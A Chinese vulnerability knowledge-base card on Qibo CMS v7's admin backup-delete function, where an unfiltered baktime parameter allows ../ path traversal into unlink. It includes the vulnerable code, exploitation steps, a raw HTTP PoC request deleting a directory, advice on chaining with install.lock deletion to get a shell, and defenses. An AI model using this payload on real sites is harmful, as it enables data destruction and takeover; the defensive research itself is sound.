---
id: web-php-qibo-cms-admin-mysql-del-baktime-del-file-arbitrary-delete
title: 齐博CMS v7 后台任意文件/目录删除：mysql 删除备份把 $baktime 直拼 cache/mysql_bak/ 交 del_file() 无过滤 unlink，baktime=../hack 跳出目录
type: scenario
domain: web
path: web/php
technique: qibo-cms-admin-mysql-baktime-del-file-path-traversal-delete
tags:
- php
- cms
- qibo
- arbitrary-file-delete
- path-traversal
- unlink
- admin
- code-audit
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1366
  verified_at: '2026-12-18T16:06:33+08:00'
  notes: 已对照原文全文与 11 张图片核对：inc/function.inc.php del_file() 的 @unlink($path)（图 01 Find in Path unlink 19 matches in 9 files，line 60）、admin/mysql.php action=del 的 del_file(ROOT_PATH."cache/mysql_bak/$baktime") 与 is_dir/jump 代码（图 03）、后台删除备份页面与 Baktime 表单（图 04/05）、baktime=../hack 删除 cache/hack 目录前后对比（图 05/06）均与原文/截图一致。核对图片后已修正两处并同步 staging 草稿：备份文件名按图 04/05 为 2019-01-24.srg（原地误写 .srq），del_file 调用点变量按图 03 为 $rsdb[dirname]（原误写 $dirsdb[dirname]）。无来源 URL/作者/比赛名，domain=web 与 path=web/php 首段一致，无 affected_versions 声明。dedup 复核：与其它 CMS 后台删除备份/路径穿越 unlink 卡仅 related，非同链。未执行 PoC。
url: /docs/web/php/web-php-qibo-cms-admin-mysql-del-baktime-del-file-arbitrary-delete/
draft: false
kb_aliases:
- 齐博CMS 任意文件删除
- 7bocms del_file
- baktime 路径穿越
- mysql_bak 删除备份
- del_file unlink
- 后台删除任意文件
---

## 一句话结论

齐博CMS v7 后台“删除备份数据”功能（`admin/mysql.php`，`action=del`）把请求参数 `$baktime` 直接拼到 `ROOT_PATH."cache/mysql_bak/$baktime"` 后交给 `inc/function.inc.php` 的 `del_file()`；`del_file()` 除 `file_exists`/`is_file` 判断外不做任何过滤就 `@unlink($path)`（目录递归删除），后台管理员改 `baktime=../hack` 即可跳出备份目录删除站点根下的任意文件/目录。

## 原理

- **sink `del_file()`**（`inc/function.inc.php`）：`if(file_exists($path)){ if(is_file($path)){ if(!@unlink($path)){...} } else{ ...目录递归... } }`——只看存在性，不校验路径是否在允许目录内，不拦 `../`。
- **调用点**（`admin/mysql.php`，删除选定备份分支）：

  ```php
  elseif($action=='del'&&$Apower[mysql_del]){
      if(!$baktime){
          showmsg('请选择一个');
      }
      del_file(ROOT_PATH."cache/mysql_bak/$baktime");
      if(!is_dir(ROOT_PATH."cache/mysql_bak/$baktime")){
          jump("数据删除成功","index.php?lfj=mysql&job=del",5);
      }else{
          jump("数据删除失败,请确认目录属性为0777","index.php?lfj=mysql&job=del",5);
      }
  }
  ```

  `$baktime` 来自后台表单/请求，直接字符串拼接 → `../` 路径穿越。
- **入口与权限**：后台 `admin/index.php?lfj=mysql&action=del`（`lfj` 为后台功能文件名），需已登录且具备 `mysql_del` 权限（数据库工具 → 删除备份数据）。
- **实测**：先“备份数据库”生成 `cache/mysql_bak/2019-01-24.srg`，抓包把 `baktime` 改为 `../hack` 提交 → `cache/hack` 目录被删除（原文截图：删除前后 cache 目录对比）。
- **为什么要紧**：后台任意文件删除可删安装锁文件（如 `install/install.lock`）、配置文件、`.htaccess` 等，为“重装 getshell”或其它漏洞铺路，也能直接破坏站点。
- 原文还发现 `admin/mysql.php` 里还有 `del_file(ROOT_PATH."$rsdb[dirname]/")`、`del_file(ROOT_PATH."$dirname")`、`del_file(ROOT_PATH.$value)` 等多处调用，同函数同拼接思路，其它参数也可能可穿越。

## 触发条件

- 齐博CMS v7 后台已登录并拥有 `mysql_del` 权限。
- `admin/index.php?lfj=mysql&action=del` 的 `baktime` 参数可控（表单提交，POST）。
- 目标路径对 PHP 进程可删（Linux 看目录权限）。

## 利用步骤

1. 登录后台 → 数据库工具 → 备份数据库，拿到形如 `2019-01-24.srg` 的备份名；或直接进“删除备份数据”页面。
2. 抓包：`POST /admin/index.php?lfj=mysql&action=del`，表单 `baktime=2019-01-24.srg`（还有 Submit 按钮）。
3. 把 `baktime` 改为 `../hack`（要删目录）或 `../config/xxx.php`（要删文件），发包。
4. 返回“数据删除成功”，目标文件/目录被删（原文 `cache` 下 `hack` 目录消失）。
5. 可继续删 `install` 锁文件等，配合重装或其它漏洞继续利用。

## PoC

```http
POST /7bocms/admin/index.php?lfj=mysql&action=del HTTP/1.1
Host: 127.0.0.1:12345
Content-Type: application/x-www-form-urlencoded
Content-Length: 66
Cookie: <admin session>

baktime=../hack&Submit=%E5%88%A0%E9%99%A4%E6%95%B0%E6%8D%AE
```

## 变体与关联

- 同 CMS 其它卡：[[web-php-rce-qibo-cms-variable-overwrite-eval-db-webshell]]、[[web-php-deserialization-qibo-cms-image-headers-phar-avatar-thinkphp50-webshell]]。
- 变体：`admin/mysql.php` 其它 `del_file(ROOT_PATH."$rsdb[dirname]/"...)`、`del_file(ROOT_PATH."$dirname")`、`del_file(ROOT_PATH.$value)` 调用点（原文 Find In Path 截图）可能同样可穿越。
- 同类后台任意文件删除：[[web-php-yxcms-admin-files-del-photo-delpic-arbitrary-file-delete]]、[[web-php-wuzhicms-attachment-del-url-arbitrary-file-delete]] 等。
- 边界：`del_file` 只做 file_exists/is_file 判断；固定前缀 `ROOT_PATH."cache/mysql_bak/"` 可用足够 `../` 跳到站点根任意路径（原文只验证到站点内）；PHP 进程需对目标有删除权限。

## 检测与防御

- 删除前对拼接路径 `realpath()` 并校验必须以 `ROOT_PATH.cache/mysql_bak/` 为前缀；`baktime` 做白名单（只能取已生成备份列表）或 `basename()` + 过滤 `../`。
- 后台权限最小化；关键目录/文件（install.lock、config 等）设只读或不可写。
- 检测：后台 `lfj=mysql&action=del` 请求中 `baktime` 含 `../`/`..\\`；备份目录外文件被删（文件完整性监控）；后台异常删除操作日志。
